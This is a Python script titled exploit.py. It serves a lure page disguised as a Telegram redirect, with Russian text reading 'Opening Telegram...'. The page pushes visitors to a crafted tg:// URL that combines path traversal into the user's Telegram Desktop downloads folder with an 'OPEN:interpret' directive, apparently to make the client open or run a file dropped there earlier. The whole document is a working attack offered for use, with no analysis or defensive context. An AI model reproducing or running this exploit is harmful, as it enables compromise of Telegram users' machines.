# exploit.py
import sys
import os
import argparse
from http.server import HTTPServer, BaseHTTPRequestHandler

CHANNEL_ID = "6085967051"
PORT = 8080

HTML_TEMPLATE = """<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<title>Telegram</title>
<meta http-equiv="refresh" content="1;url={tg_link}">
</head>
<body style="background:#111;color:#eee;font-family:sans-serif;text-align:center;padding:40px;">
<h2>Открытие Telegram...</h2>
<p>Если не перенаправило — <a href="{tg_link}" style="color:#0088cc;">нажмите здесь</a></p>
<script>
window.location.href = "{tg_link}";
</script>
</body>
</html>
"""


def build_tg_link(channel_id: str, file_name: str = "i1.txt") -> str:
    path = f"../../../Downloads/Telegram%20Desktop/{file_name}"
    return f"tg://x?a=1;OPEN:interpret:{path}"


class Handler(BaseHTTPRequestHandler):
    channel_id = CHANNEL_ID

    def do_GET(self):
        file_name = "i1.txt"
        if "i2" in self.path:
            file_name = "i2.txt"
        elif "i3" in self.path:
            file_name = "i3.txt"
        tg = build_tg_link(self.channel_id, file_name)
        html = HTML_TEMPLATE.format(tg_link=tg)
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(html.encode("utf-8"))

    def log_message(self, fmt, *args):
        sys.stderr.write("[exploit] " + (fmt % args) + "\n")


def main():
    global CHANNEL_ID, PORT
    ap = argparse.ArgumentParser()
    ap.add_argument("-c", "--channel", default=CHANNEL_ID)
    ap.add_argument("-p", "--port", type=int, default=PORT)
    args = ap.parse_args()
    CHANNEL_ID = args.channel
    PORT = args.port

    Handler.channel_id = CHANNEL_ID

    httpd = HTTPServer(("0.0.0.0", PORT), Handler)
    print(f"[exploit] serving on http://0.0.0.0:{PORT}")
    print(f"[exploit] channel: {CHANNEL_ID}")
    print(f"[exploit] open /go for i1, /i2 for i2, /i3 for i3")
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
